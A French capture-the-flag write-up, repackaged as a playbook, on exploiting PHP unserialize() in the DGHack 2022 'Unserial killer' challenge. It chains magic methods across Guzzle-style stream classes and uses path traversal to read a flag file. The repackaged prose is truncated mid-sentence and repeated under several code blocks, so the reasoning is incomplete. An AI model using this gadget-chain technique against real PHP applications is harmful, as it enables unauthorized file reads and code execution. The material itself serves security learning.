# Unserial killer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE98F5EE3EDED449`
> Repository: apoirrier/CTFs-writeups
> Original path: DGHack2022/Web/Unserial.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2022/Web/Unserial.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** DGHack 2022
**Difficulty:** 

## Description

On se connecte sur le site Web, et on arrive sur une page qui nous donne le code source du site. Pratique. Voici le code PHP pour la page principale : index.php Rien de très surprenant, la page inclus le fichier functions.php et appelle la fonction display qui est ensuite affichée. Allons voir le fichier en question: functions.php Le fichier est plus intéressant : soit on se dirige sur la page sans argument, et on obtient la page principale, soit on peut mettre l'argument download et alors on va récupérer les sources du site, soit on peut mettre un argument data: la valeur est alors désérialisée. D'après le manuel PHP: Ne passez pas d'entrée utilisateur non fiable à la fonction unserialize() quelle que soit la valeur de allowed_classes dans options. La délinéarisation peut résulter en une exécution de code chargé et exécuté lors de l'instanciation et l'autochargement d'objet, et ainsi, u

## Concept

Reproduce the documented solution for Unserial killer and recover the flag.

## Objective

Reproduce the documented solution for Unserial killer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed.

## Indicators

- Où est le flag ? Quelles classes sont présentes ?
- Point d'entrée
- Point d'entrée (command 2)
- Point d'entrée (command 3)

## Tools

file

## Phases

### flag_recovery: Où est le flag ? Quelles classes sont présentes ?

On voit immédiatement le flag dans le fichier config.php: config.php On a également plusieurs librairies PHP qui sont chargées grâce à composer. C'est probablement avec ces classes qu'on arrivera à créer une classe qui nous permette d'afficher le contenu du flag. Pour comprendre la désérialisation, j'ai utilisé cette ressource.

```php
<?php

$FLAG = "SET_FLAG_HERE";
```

### analysis: Point d'entrée

Le point d'entrée d'une désérialisation, c'est une méthode magique de PHP. Parmi les plus utiles: toString() lorsque la classe est affichée (ce n'est pas le cas ici); destruct(): lorsque l'objet est détruit; wakeup(): lorsque l'objet est désérialisé. Les deux dernières nous intéressent, je cherche donc toutes ces méthodes dans les fichiers fournis. Il n'y en a pas des masses, seulement 4 à regarder: FnStream.php Les fonctions de FnStream ne nous aident pas beaucoup, l'une arrête complètement not

```php
/**
     * The close method is called on the underlying stream only if possible.
     */
    public function __destruct()
    {
        die("Removing FnStream Object");
    }

    /**
     * An unserialize would allow the __destruct to run when the unserialized value goes out of scope.
     *
     * @throws \LogicException
     */
    public function __wakeup()
    {
        unset($this->_fn_getMetadata);
        unset($this->_fn_close);
        unset($this->_fn_detach);
        unset($this->_fn_eof);
        unset($this->_fn_isSeekable);
        unset($this->_fn_rewind);
        unset($this->_fn___toString);
        unset($this->_fn_seek);
        unset($this->_fn_isWritable);
        unset($this->_fn_write);
        unset($this->_fn_getContents);
        unset($this->_fn_getSize);
        unset($this->_fn_tell);
        unset($this->_fn_isReadable);
        unset($this->_fn_read);
        echo "Disabling easy peasy attributes" . PHP_EOL;
    }
```

### analysis: Point d'entrée (command 2)

Le point d'entrée d'une désérialisation, c'est une méthode magique de PHP. Parmi les plus utiles: toString() lorsque la classe est affichée (ce n'est pas le cas ici); destruct(): lorsque l'objet est détruit; wakeup(): lorsque l'objet est désérialisé. Les deux dernières nous intéressent, je cherche donc toutes ces méthodes dans les fichiers fournis. Il n'y en a pas des masses, seulement 4 à regarder: FnStream.php Les fonctions de FnStream ne nous aident pas beaucoup, l'une arrête complètement not

```php
public function __wakeup()
{
    throw new \RuntimeException('Prophecy object cannot be instanciated');
}
```

### analysis: Point d'entrée (command 3)

Le point d'entrée d'une désérialisation, c'est une méthode magique de PHP. Parmi les plus utiles: toString() lorsque la classe est affichée (ce n'est pas le cas ici); destruct(): lorsque l'objet est détruit; wakeup(): lorsque l'objet est désérialisé. Les deux dernières nous intéressent, je cherche donc toutes ces méthodes dans les fichiers fournis. Il n'y en a pas des masses, seulement 4 à regarder: FnStream.php Les fonctions de FnStream ne nous aident pas beaucoup, l'une arrête complètement not

```php
public function __destruct()
{
    $this->customMetadata->closeContent($this->size);
}
```

### analysis: Sortie

En cherchant le point d'entrée, j'ai également trouvé la sortie dans le fichier FnStream. En effet, il a la fonction suivante: FnStream.php On doit donc créer un objet FnStream tel que _fn_getContents soit une chaîne de caractères pointant vers config.php, et mettre display_content à true. L'inconvénient, c'est que la méthode wakeup() va effacer le contenu de _fn_getContents... On a donc deux défis: affecter la bonne valeur après désérialisation à _fn_getContents; appeler getContents. Ces deux p

```php
public function getContents()
{
    $content = "";
    if (isset($this->_fn_getContents) && is_string($this->_fn_getContents)) {
        $file = __DIR__ . $this->_fn_getContents . ".php";
        if ($this->display_content === true) {
            readfile($file);
            echo "Printing interesting file..." . PHP_EOL;
        }
    }
    return $content;
}
```

### analysis: Sortie (command 2)

En cherchant le point d'entrée, j'ai également trouvé la sortie dans le fichier FnStream. En effet, il a la fonction suivante: FnStream.php On doit donc créer un objet FnStream tel que _fn_getContents soit une chaîne de caractères pointant vers config.php, et mettre display_content à true. L'inconvénient, c'est que la méthode wakeup() va effacer le contenu de _fn_getContents... On a donc deux défis: affecter la bonne valeur après désérialisation à _fn_getContents; appeler getContents. Ces deux p

```php
/**
 * Register attribute as method
 */
public function register(string $name, $callback)
{
    if (in_array($name, self::$forbidden_attributes) === true) {
        throw new \LogicException('FnStream should never register this attribute: ' . $name);
    }
    $this->{$name} = $callback;
    $this->methods[] = [$name, $callback];
}

/**
 * Authorize an attribute to be set as method callback
 */
public function allow_attribute(string $name)
{
    if (in_array($name, self::$forbidden_attributes, true) === true) {
        $offset = array_search($name, self::$forbidden_attributes, true);
        unset(self::$forbidden_attributes[$offset]);
    }
}
```

### analysis: Sortie (command 3)

En cherchant le point d'entrée, j'ai également trouvé la sortie dans le fichier FnStream. En effet, il a la fonction suivante: FnStream.php On doit donc créer un objet FnStream tel que _fn_getContents soit une chaîne de caractères pointant vers config.php, et mettre display_content à true. L'inconvénient, c'est que la méthode wakeup() va effacer le contenu de _fn_getContents... On a donc deux défis: affecter la bonne valeur après désérialisation à _fn_getContents; appeler getContents. Ces deux p

```php
function test() {
    $fnstream = new GuzzleHttp\Psr7\FnStream(array());
    $fnstream->allow_attribute("_fn_getContents");
    $fnstream->register("_fn_getContents", "/../../../../config");
    $fnstream->getContents();
}
test();
```

### analysis: closeContent?

Revenons à notre point d'entrée. Je dois trouver une classe implémentant closeContent. Problème : il n'y a aucune fonction de ce nom dans le code ! Mais fort heureusement, les méthodes magiques de PHP nous viennent à nouveau en aide. En effet, la méthode call est appelée quand on appelle une méthode inexistante sur l'objet, ce qui est parfaitement le cas ici. Il y a deux telles méthodes: une dans ObjectProphecy qui finalement ne m'a pas aidée, l'autre dans StreamDecoratorTrait: StreamDecoratorTr

```php
/**
 * Allow decorators to implement custom methods
 *
 * @param string $method Missing method name
 * @param array  $args   Method arguments
 *
 * @return mixed
 */
public function __call($method, array $args)
{
    $result = null;
    if (is_object($this->stream) && method_exists($this->stream, "decorate")) {
        if (in_array($method, $this->getAllowedMethods()) !== true) {
            $method = $this->custom_method;
        }
        if (is_array($method) !== true) {
            $method = [$method];
        }

        $args = $args[0];

        foreach ($method as $_method) {
            if (is_callable([$this->stream, $_method])) {
                $arguments = array_shift($args);
                $result = $this->stream->$_method(...$arguments);
            }
        }
    }
    // Always return the wrapped object if the result is a return $this
    return $result === $this->stream ? $this : $result;
}
```

### analysis: closeContent? (command 2)

Revenons à notre point d'entrée. Je dois trouver une classe implémentant closeContent. Problème : il n'y a aucune fonction de ce nom dans le code ! Mais fort heureusement, les méthodes magiques de PHP nous viennent à nouveau en aide. En effet, la méthode call est appelée quand on appelle une méthode inexistante sur l'objet, ce qui est parfaitement le cas ici. Il y a deux telles méthodes: une dans ObjectProphecy qui finalement ne m'a pas aidée, l'autre dans StreamDecoratorTrait: StreamDecoratorTr

```php
public function getAllowedMethods($filter = array('close'))
{
    $classReflection = new \ReflectionClass("GuzzleHttp\Psr7\FnStream");
    $methodsReflections = $classReflection->getMethods();
    $methodNames = array_map(function (ReflectionMethod $methodReflection) {
        return $methodReflection->getName();
    }, array_values($methodsReflections));
    $methodNames = array_diff($methodNames, $filter);
    return $methodNames;
}
```

### exploitation: Solution

On peut donc créer un StreamDecoratorTrait tel que: son attribut stream soit un FnStream avec display_content à true; créer une liste de méthodes à appeler ['allow_attribute', 'register', 'getContent'] et l'assigner à custom_method; appeler closeContent de notre StreamDecoratorTrait avec pour argument un tableau avec les arguments des méthodes à appeler. Pour cela, je configure un objet Stream tel que: customMetadata est le StreamDecoratorTrait; size est le tableau des arguments. Pour créer la s

```php
public function __construct($stream, $options = [])
{
    $this->size = array(array("_fn_getContents"), array("_fn_getContents", "/../../../../config"), array(""));
    $this->customMetadata = $stream;
}
```

### exploitation: Solution (command 2)

On peut donc créer un StreamDecoratorTrait tel que: son attribut stream soit un FnStream avec display_content à true; créer une liste de méthodes à appeler ['allow_attribute', 'register', 'getContent'] et l'assigner à custom_method; appeler closeContent de notre StreamDecoratorTrait avec pour argument un tableau avec les arguments des méthodes à appeler. Pour cela, je configure un objet Stream tel que: customMetadata est le StreamDecoratorTrait; size est le tableau des arguments. Pour créer la s

```php
public function __construct(StreamInterface $stream)
{
    $this->stream = $stream;
    $this->custom_method = array("allow_attribute", "register", "getContents");
}
```

### exploitation: Solution (command 3)

On peut donc créer un StreamDecoratorTrait tel que: son attribut stream soit un FnStream avec display_content à true; créer une liste de méthodes à appeler ['allow_attribute', 'register', 'getContent'] et l'assigner à custom_method; appeler closeContent de notre StreamDecoratorTrait avec pour argument un tableau avec les arguments des méthodes à appeler. Pour cela, je configure un objet Stream tel que: customMetadata est le StreamDecoratorTrait; size est le tableau des arguments. Pour créer la s

```php
public function __construct(array $methods)
{
    $this->display_content = true;
}
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `DGHack2022/Web/Unserial.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2022/Web/Unserial.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
